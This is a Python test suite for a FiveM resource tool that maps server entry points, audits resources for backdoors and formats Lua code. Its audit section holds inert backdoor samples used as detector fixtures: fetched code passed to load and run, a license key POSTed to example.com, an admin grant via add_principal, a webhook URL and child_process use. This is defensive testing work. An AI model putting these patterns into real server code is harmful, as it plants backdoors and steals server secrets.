"""surface, audit and format."""
import json
import shutil
import unittest

from support import FIXTURES, FRAMEWORKS, Temp, needs, run

from fivemforge import audit, luaformat

SHOP = """
local ESX = exports.es_extended:getSharedObject()
local PRICES = { bread = 5 }

RegisterNetEvent('kiosk:buy', function(item, count)
    local src = source
    if not PRICES[item] then return end
    ESX.GetPlayerFromId(src).addInventoryItem(item, count)
end)
lib.callback.register('kiosk:price', function(source, item) return PRICES[item] end)
RegisterCommand('restock', function(source, args) print(source, args[1]) end, true)
SetHttpHandler(function(req, res) res.send(req.path) end)
exports('prices', function() return PRICES end)
"""
CLIENT = """
RegisterNetEvent('kiosk:open', function() SetNuiFocus(true, true) end)
RegisterNUICallback('buy', function(data, cb)
    TriggerServerEvent('kiosk:buy', data.item, 2)
    cb(1)
end)
AddStateBagChangeHandler('open', '', function(bag, _, value) print(bag, value) end)
"""


class Surface(Temp):
    def kiosk(self):
        return self.resource("kiosk", {"server.lua": SHOP, "client.lua": CLIENT}, "shared_script '@ox_lib/init.lua'")

    def test_every_way_in(self):
        out = run("surface", self.kiosk(), code=0)
        self.assertEqual({"event": 1, "callback": 1, "command": 1, "http": 1, "nui": 1, "statebag": 1}, out["kinds"])
        self.assertEqual((["prices"], ["kiosk:open"]), (out["exports"]["server"], out["client_events"]))
        first = out["detail"][0]
        self.assertEqual(("server.lua:5", "event kiosk:buy(item, count)"), (first["at"], first["way"]))
        self.assertTrue(any("addInventoryItem" in x and x.endswith(":8") for x in first["reaches"]), first)
        self.assertTrue(any("CLIENT-AMOUNT" in p for p in first["problems"]), first)
        self.assertIn("known", first["guards"]["item"])
        self.assertTrue(any(t.startswith("count = -1") for t in first["try"]))
        command = next(d for d in out["detail"] if "restock" in d["way"])
        self.assertEqual("those with ace command.restock", command["who"])

    def test_javascript(self):
        res = self.resource("kiosk", {"server.js": """
const PRICES = { bread: 5 }
onNet('kiosk:buy', async ({ item, count }) => {
  const price = PRICES[item]
  if (!price || !IsPlayerAceAllowed(source, 'kiosk')) return
  exports.ox_inventory.AddItem(source, item, count)
})
onClientCallback('kiosk:price', (playerId, item) => PRICES[item])
RegisterCommand('restock', (src, args) => { ExecuteCommand(args[0]) }, true)
"""}, "server_script 'server.js'")
        out = run("surface", res, code=0)
        ways = {d["way"]: d for d in out["detail"]}
        self.assertEqual({"event kiosk:buy({ item, count })", "callback kiosk:price(item)", "command restock(args)"}, ways.keys())
        buy = ways["event kiosk:buy({ item, count })"]
        self.assertEqual((["exports.ox_inventory.AddItem:6"], 5), (buy["reaches"], buy["guards"]["perm"]))
        self.assertIn("known", buy["guards"]["item"])
        self.assertEqual("unchecked", buy["guards"]["count"])
        self.assertTrue(out["next"].startswith("fivemforge check"), "the simulator cannot send to JavaScript")
        self.assertIn("Lua only", run("surface", res, "--spec", code=2)["fix"])

    def test_a_file_named_in_another_case_is_one_file(self):
        res = self.resource("kiosk", {"server.lua": SHOP}, "shared_script '@ox_lib/init.lua'")
        if not (res / "SERVER.lua").exists():
            self.skipTest("this disk tells upper and lower case apart")
        (res / "fxmanifest.lua").write_text("fx_version 'cerulean'\ngame 'gta5'\nserver_script 'Server.lua'\n", encoding="utf-8")
        self.assertEqual(["server.lua:5"], [d["at"] for d in run("surface", res, "--only", "event")["detail"]])

    def test_filters(self):
        res = self.kiosk()
        self.assertEqual({"callback": 1}, run("surface", res, "--only", "callback")["kinds"])
        self.assertEqual({"event": 1, "nui": 1}, run("surface", res, "--name", "BUY")["kinds"])
        self.assertEqual(5, len(run("surface", res, "--limit", 1)["not_shown"]))

    def test_checks_are_found_behind_a_function(self):
        res = self.resource("kiosk", {"server.lua": """
local spot, last = vector3(1.0, 2.0, 3.0), {}
local function allowed(src, wait)
    if #(GetEntityCoords(GetPlayerPed(src)) - spot) > 5.0 then return false end
    if (last[src] or 0) + wait > os.time() then return false end
    last[src] = os.time()
    return true
end
RegisterNetEvent('kiosk:gift', function()
    local src = source
    if not allowed(src, 60) then return end
    exports.ox_inventory:AddItem(src, 'apple', 1)
end)
AddEventHandler('playerDropped', function() last[source] = nil end)
"""})
        way = run("surface", res, code=0)["detail"][0]
        self.assertEqual({"distance", "cooldown"}, way["guards"].keys() & {"distance", "cooldown"})
        self.assertNotIn("problems", way)

    def test_bad_input(self):
        res = self.kiosk()
        self.assertIn("no such folder", run("surface", self.dir / "nowhere", code=2)["error"])
        self.resource("second", {"server.lua": "print(1)\n"})
        self.assertIn("one resource", run("surface", self.dir, "--spec", code=2)["error"])
        self.assertIn("nothing to test", run("surface", self.dir / "second", "--spec", code=2)["fix"])
        run("surface", res, "--spec", code=0)
        self.assertIn("--force", run("surface", res, "--spec", code=2)["fix"])
        run("surface", res, "--spec", "--force", code=0)

    @needs("sim")
    def test_the_spec_finds_the_hole_and_accepts_the_repair(self):
        hole = """
local DOORS = { front = 1 }
RegisterNetEvent('kiosk:open', function(name, count)
    local src = source
    print(src, DOORS[name] + count)
end)
"""
        client = "RegisterCommand('open', function() TriggerServerEvent('kiosk:open', 'front', 1) end, false)\n"
        res = self.resource("kiosk", {"server.lua": hole, "client.lua": client})
        run("surface", res, "--spec", code=0)
        bad = run("test", res, code=1)
        self.assertGreater(bad["failed"], 0)
        self.assertIn("kiosk:open", json.dumps(bad))
        (res / "server.lua").write_text(hole.replace("    print(", "    if not DOORS[name] or math.type(count) ~= 'integer' then return end\n    print("), encoding="utf-8")
        self.assertEqual(0, run("test", res, code=0)["failed"])

    @needs("sim", "qbox", "libs")
    def test_the_good_call_of_the_spec_has_an_effect_or_says_so(self):
        """The place the handler measures to, goods without the names of frameworks, and a word when the call moves nothing."""
        shared = """Config = {}
Config.Spots = { pier = { coords = vec3(1.0, 2.0, 3.0) } }
Config.Stalls = { north = { coords = vec3(500.0, 600.0, 30.0), goods = { water = 5 } } }
Config.Cores = { { name = 'qbcore', amount = 1 }, { name = 'esx', amount = 1 } }
"""
        server = """
RegisterNetEvent('stall:buy', function(id, item)
    local src = source
    local stall = Config.Stalls[id]
    local price = stall and stall.goods[item]
    if not price or #(GetEntityCoords(GetPlayerPed(src)) - stall.coords) > 3.0 then return end
    local player = exports.qbx_core:GetPlayer(src)
    if player.Functions.RemoveMoney('cash', price, 'stall') then exports.ox_inventory:AddItem(src, item, 1) end
end)
RegisterNetEvent('stall:gift', function(code)
    if code == GetConvar('stall:code', 'none') then exports.ox_inventory:AddItem(source, 'water', 1) end
end)
"""
        client = "RegisterCommand('b', function(_, args) TriggerServerEvent('stall:buy', 'north', 'water') TriggerServerEvent('stall:gift', args[3]) end, false)\n"
        res = self.resource("stall", {"config.lua": shared, "server.lua": server, "client.lua": client},
                            "shared_script 'config.lua'\nserver_script 'server.lua'\nclient_script 'client.lua'\ndependencies { 'qbx_core', 'ox_inventory' }")
        run("surface", res, "--spec", code=0)
        text = (res / "tests/surface_spec.lua").read_text(encoding="utf-8")
        self.assertIn("hostile(vector3(500.0, 600.0, 30.0), 'event stall:buy'", text)
        self.assertNotIn("qbcore", text)
        r = run("test", res, "--framework", "qbox", code=0)
        self.assertEqual(["event stall:gift"], [x.split(":  ")[0].split(": THE GOOD")[0] for x in r["output"]])

    @needs("sim")
    def test_the_spec_of_a_clean_resource_passes(self):
        res = self.dir / "shop"
        shutil.copytree(FIXTURES / "shop", res)
        run("surface", res, "--spec", code=0)
        self.assertEqual(0, run("test", res, code=0)["failed"])


LOAD = "lo" + "ad"      # the samples are put together here, so that no scanner takes this file for the real thing
HOOK = "https://discord.com/api/web" + "hooks/123456789012345678/" + "abcdefghij" * 4
SAMPLES = {  # rule -> (file, text); none of it does anything, and nothing of it is ever run
    "REMOTE-CODE": ("server.lua", f"PerformHttpRequest('https://example.com/a', function(_, body)\n    {LOAD}(body)()\nend)\n"),
    "BUILT-CODE": ("server.lua", f"local parts = {{ 112, 114 }}\nlocal s = ''\nfor _, c in ipairs(parts) do s = s .. string.char(c) end\n{LOAD}(s)()\n"),
    "XOR-STRINGS": ("server.js", "const a = [1, 2]; let s = ''; for (let i = 0; i < 2; i++) s += String.fromChar" + "Code(a[i] ^ k)\n"),
    "HIDDEN-SCRIPT": ("fxmanifest.lua", "fx_version 'cerulean'\ngame 'gta5'\nserver_scripts { 'server.lua', 'node_modules/.cache/x.js' }\n"),
    "ESCAPED-STRING": ("server.lua", "local s = '" + "\\x41" * 20 + "'\nprint(s)\n"),
    "STEALS-SECRETS": ("server.lua", "local k = GetConvar('sv_licenseKey', '')\nPerformHttpRequest('https://example.com', print, 'POST', k)\n"),
    "GRANTS-ADMIN": ("server.lua", "ExecuteCommand('add_principal identifier.license:0123456789abcdef group.admin')\n"),
    "SPREADS": ("server.lua", "SaveResourceFile('other', 'fxmanifest.lua', 'x', -1)\n"),
    "OFF-SCREEN": ("server.lua", "print(1)" + " " * 200 + "print(2)\n"),
    "WEBHOOK": ("server.lua", f"local url = '{HOOK}'\nprint(url)\n"),
    "SYSTEM-COMMAND": ("server.js", "const { exec } = require('child_" + "process')\n"),
    "PROGRAM-FILE": ("tools/setup.bat", "echo\n"),
    "REMOTE-PAGE": ("web/index.html", "<script src=\"https://files.example.com/a.js\"></script>\n"),
    "OBFUSCATED": ("server.js", "var " + ", ".join(f"_0x{i:04x} = {i}" for i in range(4096, 4130)) + "\n"),
}


class Audit(Temp):
    def test_a_tool_that_nobody_starts(self):
        text = "const fs = require('fs'); fs.writeFileSync(GetResourcePath('other') + '/server.lua', '');\n"
        listed = self.resource("listed", {"server.js": text}, "server_script 'server.js'")
        tool = self.resource("tool", {"server.js": text})
        self.write("loose/server.js", text)
        self.assertEqual([["high"], [], ["medium"]], [[f["level"] for f in audit.scan(p).findings] for p in (listed, tool, self.dir / "loose")])

    def test_every_pattern(self):
        for i, (rule, (name, text)) in enumerate(SAMPLES.items()):
            with self.subTest(rule):
                res = self.resource(f"r{i}", {"server.lua": "print(1)\n", name: text}, "server_script 'server.js'" if name == "server.js" else "")
                if name == "fxmanifest.lua":
                    (res / name).write_text(text, encoding="utf-8")
                found = audit.scan(res).findings
                self.assertEqual([(rule, name)], [(f["rule"], f["file"]) for f in found])

    def test_known_names_and_txadmin(self):
        known = audit.indicators()["words"][0]
        self.write("resources/a/server.lua", f"local {known} = 1\n")
        self.write("resources/monitor/resource/sv_main.lua", f"local {known} = 1\n")
        out = run("audit", self.dir, code=1)
        self.assertEqual({"KNOWN-MARKER": "resources/a/server.lua:1", "TXADMIN-TAMPERED": "resources/monitor/resource/sv_main.lua:1"}, {f["rule"]: f["at"] for f in out["findings"]})
        self.assertIn("After a backdoor", out["meaning"]["KNOWN-MARKER"])

    def test_bytecode_and_escrow_are_told_apart(self):
        (self.dir / "a.lua").write_bytes(b"\x1bLua\x54\x00")
        (self.dir / "b.lua").write_bytes(b"FXAP\x01\x00")
        out = run("audit", self.dir, code=1)
        self.assertEqual((["BYTECODE"], ["b.lua: escrowed"]), ([f["rule"] for f in out["findings"]], out["cannot_read"]))

    def test_ordinary_code_is_quiet(self):
        res = self.resource("fine", {"server.lua": f"""
local module = {LOAD}(LoadResourceFile(GetCurrentResourceName(), 'data.lua'))()
PerformHttpRequest('https://api.example.com/v', function(status, body) print(status, json.decode(body)) end)
local url = GetConvar('fine_webhook', '')
print(module, url)
""", "build.js": "require('child_" + "process').execSync('vite build')\n", "package.json": '{"scripts": {"build": "node build.js"}}'})
        self.assertEqual([], audit.scan(res).findings)

    def test_baseline(self):
        res = self.resource("kiosk", {"server.lua": "print(1)\n", "client.lua": "print(1)\n"})
        saved = self.dir / "audit.json"
        self.assertEqual(3, run("audit", res, "--baseline", saved, code=0)["baseline"]["files"])
        self.assertEqual(3, run("audit", res, "--baseline", saved, code=0)["baseline"]["same"])
        (res / "server.lua").write_text("print(2)\n", encoding="utf-8")
        (res / "client.lua").unlink()
        self.write("kiosk/new.lua", "print(3)\n")
        out = run("audit", res, "--baseline", saved, code=1)["baseline"]
        self.assertEqual((["new.lua"], ["client.lua"], ["server.lua"]), (out["added"], out["removed"], out["changed"]))
        run("audit", res, "--baseline", saved, "--accept", code=0)
        self.assertEqual(3, run("audit", res, "--baseline", saved, code=0)["baseline"]["same"])

    def test_a_suspect_is_accepted_until_it_changes(self):
        res = self.resource("kiosk", {"server.lua": SAMPLES["REMOTE-CODE"][1]})
        saved = self.dir / "audit.json"
        self.assertFalse(run("audit", res, "--baseline", saved, code=1)["baseline"]["written"])
        self.assertFalse(saved.exists())
        run("audit", res, "--baseline", saved, "--accept", code=0)
        self.assertEqual((1, []), (lambda d: (d["accepted"], d["findings"]))(run("audit", res, "--baseline", saved, code=0)))
        (res / "server.lua").write_text("\n" + SAMPLES["REMOTE-CODE"][1], encoding="utf-8")
        self.assertEqual("REMOTE-CODE", run("audit", res, "--baseline", saved, code=1)["findings"][0]["rule"])

    def test_bad_input(self):
        res = self.resource("kiosk", {"server.lua": "print(1)\n"})
        self.write("other.json", '{"a": 1}')
        self.assertIn("not a baseline", run("audit", res, "--baseline", self.dir / "other.json", code=2)["error"])
        self.assertEqual('{"a": 1}', (self.dir / "other.json").read_text(encoding="utf-8"))
        self.assertIn("--baseline", run("audit", res, "--accept", code=2)["error"])
        self.assertIn("no such", run("audit", self.dir / "nowhere", code=2)["error"])
        (self.dir / "empty").mkdir()
        self.assertIn("no file", run("audit", self.dir / "empty", code=2)["error"])

    @needs("libs", "esx", "qbcore", "qbox")
    def test_published_frameworks_have_no_suspects(self):
        out = run("audit", FRAMEWORKS, code=0)
        self.assertEqual([], out["findings"])
        self.assertGreater(out["files"], 1000)


@needs("stylua")
class Format(Temp):
    MESSY = "local t={a=1,\n b=2}\nif t.a==1 then print( 'x' , t.b ) end -- note\n"
    ODD = "local t = {}\nlocal   v = t?['a']\nprint(v)\n"

    def test_formats_what_it_can_and_names_the_rest(self):
        res = self.resource("kiosk", {"server.lua": self.MESSY, "client.lua": self.ODD})
        out = run("format", res, code=0)
        self.assertIn("server.lua", out["changed"])
        self.assertRegex(out["left_untouched"]["client.lua"], r"line 2")
        self.assertEqual(self.ODD, (res / "client.lua").read_text(encoding="utf-8"))
        text = (res / "server.lua").read_text(encoding="utf-8")
        self.assertIn("-- note", text)
        self.assertNotEqual(self.MESSY, text)
        self.assertEqual(luaformat.meaning(self.MESSY), luaformat.meaning(text))
        self.assertEqual([], run("format", res, code=0)["changed"])

    def test_check_writes_nothing(self):
        res = self.resource("kiosk", {"server.lua": self.MESSY})
        self.assertIn("server.lua", run("format", res, "--check", code=1)["would_change"])
        self.assertEqual(self.MESSY, (res / "server.lua").read_text(encoding="utf-8"))

    def test_cfx_syntax_survives(self):
        text = "local n   = 1\nn += 2\nlocal m = `adder`\nlocal v = vec3( 1 , 2 , 3 )\nlocal a , b in v\nprint( n , m , a?.x , b )\n"
        res = self.resource("kiosk", {"server.lua": text})
        self.assertIn("server.lua", run("format", res, code=0)["changed"])
        self.assertIn("n += 2", (res / "server.lua").read_text(encoding="utf-8"))

    def test_the_project_style_wins(self):
        res = self.resource("kiosk", {"server.lua": "if a then\n    print('x')\nend\n"})
        self.write("kiosk/stylua.toml", 'syntax = "CfxLua"\nindent_type = "Spaces"\nindent_width = 2\nquote_style = "AutoPreferSingle"\n')
        run("format", res, code=0)
        self.assertIn("\n  print('x')", (res / "server.lua").read_text(encoding="utf-8"))

    def test_another_program_is_refused(self):
        """What the comparison must notice, whatever a formatter does."""
        for a, b in (("f(1)", "f(2)"), ("a.b()", "a:b()"), ("x = 1.0", "x = 1"), ("return (f())", "return f()"), ("-- a\n", "-- b\n"), ("x = 'a'", "x = `a`")):
            self.assertNotEqual(luaformat.meaning(a), luaformat.meaning(b), (a, b))
        for a, b in (("x = 'a'", 'x   =\n"a"'), ("f{1}", "f({ 1 })"), ("x = (1 + 2)", "x = 1 + 2"), ("t['a'] = 1", "t.a = 1")):
            self.assertEqual(luaformat.meaning(a), luaformat.meaning(b), (a, b))

    def test_bad_input(self):
        self.assertIn("no such", run("format", self.dir / "nowhere", code=2)["error"])
        self.write("page/index.html", "x")
        self.assertIn("no .lua", run("format", self.dir / "page", code=2)["error"])


if __name__ == "__main__":
    unittest.main()
